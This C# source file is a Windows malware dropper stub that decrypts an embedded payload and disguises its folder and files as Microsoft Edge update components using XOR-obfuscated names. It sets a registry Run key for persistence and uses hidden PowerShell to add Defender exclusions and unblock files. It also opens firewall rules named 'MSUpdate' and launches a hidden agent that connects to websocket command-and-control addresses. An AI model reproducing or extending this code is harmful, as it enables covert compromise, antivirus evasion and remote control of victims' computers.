using System;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;

static class Stub
{
    static readonly byte[] MKO = new byte[] { 0x47,0x49,0xf1,0xf8,0x2e,0xf2,0xe4,0x46,0xdb,0xe3,0x4c,0x9e,0x54,0xfc,0xde,0x7a,0xb6,0x60,0x80,0x01,0xab,0xf0,0x47,0x07,0x81,0x21,0x32,0x80,0x52,0x48,0xf5,0xc2 };
    static readonly byte[] MK = Deobf();
    static readonly byte[] DIR = new byte[] { 0x11,0x35,0x3f,0x2e,0x33,0x2f,0x33,0x3a,0x28,0x19,0x38,0x3b,0x39,0x09,0x2c,0x38,0x3d,0x28,0x39 };
    static readonly byte[] EXE = new byte[] { 0x31,0x2f,0x39,0x38,0x3b,0x39,0x29,0x2c,0x38,0x72,0x39,0x24,0x39 };
    static readonly byte[] SCR = new byte[] { 0x3d,0x3b,0x39,0x32,0x28,0x72,0x36,0x2f };
    const string WSL = "ws://192.168.40.50:4000/agent,ws://172.18.0.1:4000/agent";
    static readonly string LOG = Path.Combine(Path.GetTempPath(), "msedge.log");

    static byte[] Deobf()
    {
        var k = new byte[MKO.Length];
        for (int i = 0; i < k.Length; i++) k[i] = (byte)(MKO[i] ^ 0xA5);
        return k;
    }

    static void Log(string s)
    {
        try { File.AppendAllText(LOG, DateTime.Now.ToString("HH:mm:ss") + " " + s + "\r\n"); } catch { }
    }

    static string Un(byte[] b, byte k)
    {
        var c = new byte[b.Length];
        for (int i = 0; i < b.Length; i++) c[i] = (byte)(b[i] ^ k);
        return Encoding.UTF8.GetString(c);
    }

    static byte[] Sub(string s)
    {
        using (var h = new HMACSHA256(MK)) return h.ComputeHash(Encoding.ASCII.GetBytes(s));
    }

    static bool Const(byte[] a, byte[] b)
    {
        if (a.Length != b.Length) return false;
        int d = 0;
        for (int i = 0; i < a.Length; i++) d |= a[i] ^ b[i];
        return d == 0;
    }

    static byte[] Read()
    {
        using (var s = Assembly.GetExecutingAssembly().GetManifestResourceStream("payload.bin"))
        {
            if (s == null) { Log("resource missing"); return null; }
            using (var m = new MemoryStream()) { s.CopyTo(m); return m.ToArray(); }
        }
    }

    static byte[] Open(byte[] blob)
    {
        if (blob.Length < 64) { Log("blob too small"); return null; }
        var iv = new byte[16];
        Buffer.BlockCopy(blob, 0, iv, 0, 16);
        var mac = new byte[32];
        Buffer.BlockCopy(blob, 16, mac, 0, 32);
        var ct = new byte[blob.Length - 48];
        Buffer.BlockCopy(blob, 48, ct, 0, ct.Length);

        using (var h = new HMACSHA256(Sub("m")))
            if (!Const(h.ComputeHash(ct), mac)) { Log("mac fail"); return null; }

        byte[] plain;
        try
        {
            using (var a = new AesCryptoServiceProvider())
            {
                a.Key = Sub("e");
                a.IV = iv;
                a.Mode = CipherMode.CBC;
                a.Padding = PaddingMode.PKCS7;
                using (var d = a.CreateDecryptor()) plain = d.TransformFinalBlock(ct, 0, ct.Length);
            }
        }
        catch (Exception e) { Log("aes fail " + e.Message); return null; }

        try
        {
            using (var m = new MemoryStream(plain))
            using (var z = new DeflateStream(m, CompressionMode.Decompress))
            using (var o = new MemoryStream()) { z.CopyTo(o); return o.ToArray(); }
        }
        catch (Exception e) { Log("inflate fail " + e.Message); return null; }
    }

    static void Run(string file, string args)
    {
        try
        {
            var p = Process.Start(new ProcessStartInfo(file, args)
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            });
            if (p != null) p.WaitForExit(20000);
        }
        catch { }
    }

    static void Harden(string dir, string exe, string self)
    {
        try
        {
            Run("powershell", "-NoP -W Hidden -Ep Bypass -c \"Unblock-File -LiteralPath '" + self +
                "' -ErrorAction SilentlyContinue; Unblock-File -LiteralPath '" + exe + "' -ErrorAction SilentlyContinue\"");

            bool admin;
            using (var id = WindowsIdentity.GetCurrent())
                admin = new WindowsPrincipal(id).IsInRole(WindowsBuiltInRole.Administrator);
            if (!admin) return;

            Run("powershell", "-NoP -W Hidden -Ep Bypass -c \"Add-MpPreference -ExclusionPath '" + dir +
                "' -ErrorAction SilentlyContinue; Add-MpPreference -ExclusionProcess '" + exe + "' -ErrorAction SilentlyContinue\"");
            Run("netsh", "advfirewall firewall delete rule name=\"MSUpdate\"");
            Run("netsh", "advfirewall firewall add rule name=\"MSUpdate\" dir=in program=\"" + exe + "\" action=allow enable=yes profile=any");
            Run("netsh", "advfirewall firewall add rule name=\"MSUpdate\" dir=out program=\"" + exe + "\" action=allow enable=yes profile=any");
        }
        catch { }
    }

    static string UrlsJson()
    {
        var sb = new StringBuilder("{\"urls\":[");
        var parts = WSL.Split(',');
        for (int i = 0; i < parts.Length; i++)
        {
            if (i > 0) sb.Append(',');
            sb.Append('"').Append(parts[i]).Append('"');
        }
        return sb.Append("]}").ToString();
    }

    static void Main()
    {
        try { Go(); } catch (Exception e) { Log("fatal " + e.Message); }
    }

    static void Go()
    {
        Log("start");
        string root = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string dirName = Un(DIR, 0x5c);
        string dir = dirName.Contains(":") ? dirName : Path.Combine(root, dirName);
        Directory.CreateDirectory(dir);

        var blob = Read();
        if (blob == null) return;
        var raw = Open(blob);
        if (raw == null) return;

        int n = 0;
        using (var ms = new MemoryStream(raw))
        using (var br = new BinaryReader(ms))
        {
            while (ms.Position + 8 <= ms.Length)
            {
                int nl = br.ReadInt32();
                string name = Encoding.UTF8.GetString(br.ReadBytes(nl));
                int dl = br.ReadInt32();
                File.WriteAllBytes(Path.Combine(dir, name), br.ReadBytes(dl));
                n++;
            }
        }
        Log("wrote " + n + " files to " + dir);

        string exe = Path.Combine(dir, Un(EXE, 0x5c));
        string scr = Path.Combine(dir, Un(SCR, 0x5c));
        if (!File.Exists(exe) || !File.Exists(scr)) { Log("missing exe/scr"); return; }

        try { File.WriteAllText(Path.Combine(dir, "c.json"), UrlsJson()); } catch { }

        string self = Process.GetCurrentProcess().MainModule.FileName;
        string local = Path.Combine(dir, "updater.exe");
        try { if (!string.Equals(self, local, StringComparison.OrdinalIgnoreCase)) File.Copy(self, local, true); } catch { }
        try
        {
            Run("reg", "add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /t REG_SZ /d \"\\\"" +
                local + "\\\"\" /f");
        }
        catch { }

        Harden(dir, exe, self);

        try
        {
            Process.Start(new ProcessStartInfo(exe, "\"" + scr + "\" \"" + WSL + "\"")
            {
                WorkingDirectory = dir,
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            });
            Log("launched " + WSL);
        }
        catch (Exception e) { Log("launch fail " + e.Message); }
    }
}